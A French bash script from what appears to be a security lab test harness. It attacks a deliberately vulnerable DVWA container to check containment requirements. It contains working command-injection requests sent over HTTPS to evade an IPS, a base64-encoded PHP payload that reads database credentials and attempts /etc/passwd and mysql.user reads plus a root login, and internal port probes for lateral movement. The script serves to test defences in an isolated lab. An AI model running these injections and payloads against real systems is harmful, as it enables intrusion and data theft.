# shellcheck shell=bash disable=SC2154
# Actions offensives du scénario S3, exécutées SUR KALI (côté WAN, attaquant).
# Concaténé par run_remote derrière lab.conf + un préambule (NONCE). Jamais lancé seul.
#
# Cadre : lab isolé, cible DVWA volontairement vulnérable, aucun utilisateur réel.
# Récit : un attaquant obtient l'exécution de code dans le conteneur DVWA, puis on mesure
#         ce qu'il peut atteindre ensuite (test direct de R2 : rayon d'action après compromission).
#
# Chaque étape émet une ligne RESULT|ID|EXIGENCE|STATUT|description|détail (même format que les sondes).
# STATUT : PASS = confinement vérifié · INFO = fait offensif attendu (gain de l'attaquant, limite assumée).

B="https://$PF_WAN_IP"            # on passe par HTTPS : opaque à Suricata (SDR-003), l'IPS ne voit rien
BH="http://$PF_WAN_IP"            # pour le contraste : en clair, l'IPS bloque l'injection de commande
JAR=$(mktemp)
trap 'rm -f "$JAR"' EXIT
R() { printf 'RESULT|%s|%s|%s|%s|%s\n' "$1" "$2" "$3" "$4" "${5:-}"; }

ci() { curl -sk -c "$JAR" -b "$JAR" -m 15 "$@"; }
login_token() { ci "$1" | grep -oE "user_token' value='[a-f0-9]+" | grep -oE '[a-f0-9]{32}' | head -1; }

# Exécute UNE commande shell dans le conteneur via l'injection, et renvoie sa sortie délimitée.
# L'injection « ip=; … » fait exécuter la commande à la suite du ping de DVWA (sécurité « low »).
rce() {
  ci -b "security=low" \
     --data-urlencode "ip=; echo __B__ && { $1 ; } 2>&1 ; echo __E__" \
     --data "Submit=Submit" "$B/vulnerabilities/exec/?nonce=$NONCE" \
    | awk '/__E__/{f=0} f; /__B__/{f=1}'
}

# --- Phase A — Prise de pied : RCE dans le conteneur, via HTTPS (contournement de l'IDS/IPS) --------
t=$(login_token "$B/login.php?nonce=$NONCE")
ci --data-urlencode "username=admin" --data-urlencode "password=password" \
   --data-urlencode "user_token=$t" --data "Login=Login" "$B/login.php?nonce=$NONCE" -o /dev/null -L
id_out=$(rce 'id; hostname')
whoami=$(printf '%s\n' "$id_out" | grep -oE 'uid=[0-9]+\([a-z-]+\)' | head -1)
chost=$(printf '%s\n' "$id_out" | tail -1)
if [ -n "$whoami" ]; then
  R S3-A1 R2 INFO "Exécution de code obtenue dans le conteneur DVWA (via HTTPS)" "$whoami, conteneur $chost"
else
  R S3-A1 R2 FAIL "Exécution de code obtenue dans le conteneur DVWA (via HTTPS)" "pas de RCE : ${id_out:-aucune sortie}"
fi

# Contraste : la MÊME injection en clair (HTTP) doit être coupée par l'IPS (règle 9000003, drop).
http_clear=$(curl -sk -m 10 -o /dev/null -w '%{http_code}' \
  --data-urlencode "ip=; id" --data "Submit=Submit" "$BH/vulnerabilities/exec/?nonce=$NONCE-clair" 2>/dev/null || true)
if [ "$http_clear" = "000" ]; then
  R S3-A2 DET-02 PASS "Même injection en clair (HTTP) coupée par l'IPS" "aucune réponse (flux jeté)"
else
  R S3-A2 DET-02 INFO "Même injection en clair (HTTP) non coupée" "HTTP $http_clear (IPS en IDS ?)"
fi
R S3-A3 SDR-003 INFO "HTTPS non inspecté par l'IPS : la détection réseau seule ne suffit pas" "d'où le confinement ci-dessous"

# --- Phase B — Butin : la base applicative (risque résiduel assumé, SDR-001) ------------------------
# Charge utile PHP (le conteneur n'a pas de client mysql) transportée en base64 pour éviter l'échappement.
read -r -d '' PHP <<'PHP' || true
<?php
mysqli_report(MYSQLI_REPORT_OFF);
$h=getenv("DB_SERVER"); $u=getenv("DB_USER")?:"dvwa"; $p=getenv("DB_PASSWORD"); $port=(int)(getenv("DB_PORT")?:3306);
$m=@new mysqli($h,$u,$p,"dvwa",$port);
if($m->connect_errno){echo "CONNECT=ERROR\n";exit;}
echo "CONNECT=OK\n";
$r=$m->query("SELECT COUNT(*) FROM users"); echo "LOOT=".($r?$r->fetch_row()[0]:"ERR")."\n";
$f=$m->query("SELECT LOAD_FILE('/etc/passwd')"); $v=$f?$f->fetch_row()[0]:"ERR";
echo "LOADFILE=".($v===null?"NULL":($v==="ERR"?"ERR":"DATA"))."\n";
echo "MYSQLUSER=".($m->query("SELECT COUNT(*) FROM mysql.user")?"LISIBLE":"REFUSE")."\n";
$root=@new mysqli($h,"root","","",$port);
echo "ROOTREMOTE=".($root->connect_errno?"REFUSE":"ACCEPTE")."\n";
PHP
b64=$(printf '%s' "$PHP" | base64 -w0)
db_out=$(rce "echo $b64 | base64 -d | php /dev/stdin")

get() { printf '%s\n' "$db_out" | sed -n "s/^$1=//p" | head -1; }
if [ "$(get CONNECT)" = OK ]; then
  R S3-B1 SDR-001 INFO "Base dvwa accessible avec les identifiants applicatifs (risque résiduel)" "$(get LOOT) comptes lisibles (hachages exfiltrables)"
else
  R S3-B1 SDR-001 INFO "Base dvwa inaccessible depuis le conteneur" "connexion refusée"
fi
# Confinement dans MariaDB (moindre privilège, SEC-05) : l'attaquant ne dépasse pas sa base.
check_db() { # ID VALEUR_ATTENDUE CLE DESCRIPTION
  local got; got=$(get "$3")
  if [ "$got" = "$2" ]; then R "$1" SEC-05 PASS "$4" "$got"
  else R "$1" SEC-05 FAIL "$4" "${got:-aucune réponse}"; fi
}
check_db S3-C1 NULL   LOADFILE   "Lecture de fichiers via SQL refusée (LOAD_FILE)"
check_db S3-C2 REFUSE MYSQLUSER  "Table mysql.user illisible (pas de vol de comptes SGBD)"
check_db S3-C3 REFUSE ROOTREMOTE "Connexion root MariaDB depuis la DMZ refusée"

# --- Phase C — Déplacement latéral depuis le conteneur (filtrage de sortie de l'hôte, SEC-06) -------
# Test de joignabilité TCP depuis le conteneur, en PHP (fsockopen). Un seul chemin doit s'ouvrir : MariaDB.
probe_tcp() { # HÔTE PORT
  rce "php -r '\$f=@fsockopen(\"$1\",$2,\$e,\$s,3); echo \$f?\"OPEN\":\"CLOSED\"; echo \"\n\";'" | grep -oE 'OPEN|CLOSED' | head -1
}
if [ "$(probe_tcp "$VM_LAN_IP" 3306)" = OPEN ]; then
  R S3-D0 SEC-06 INFO "Seul débouché autorisé : conteneur -> MariaDB:3306" "ouvert (liste blanche DOCKER-USER)"
else
  R S3-D0 SEC-06 INFO "Conteneur -> MariaDB:3306" "fermé"
fi
# Tout le reste doit être coupé par l'hôte (chaque tentative génère un LAB-EGRESS-DROP tracé).
for spec in \
  "$VM_LAN_IP:22:sshd vm-lan"          "$VM_LAN_IP:2222:bastion"        "$VM_LAN_IP:3000:Grafana" \
  "$VM_LAN_IP:3100:Loki"               "$VM_LAN_IP:3500:relais Loki"    "$PF_DMZ_IP:443:admin pfSense" \
  "1.1.1.1:443:Internet"; do
  host=${spec%%:*}; rest=${spec#*:}; port=${rest%%:*}; label=${rest#*:}
  if [ "$(probe_tcp "$host" "$port")" = CLOSED ]; then
    R S3-D1 SEC-06 PASS "Rebond conteneur -> $label ($host:$port) bloqué par l'hôte" "injoignable"
  else
    R S3-D1 SEC-06 FAIL "Rebond conteneur -> $label ($host:$port) bloqué par l'hôte" "JOIGNABLE"
  fi
done
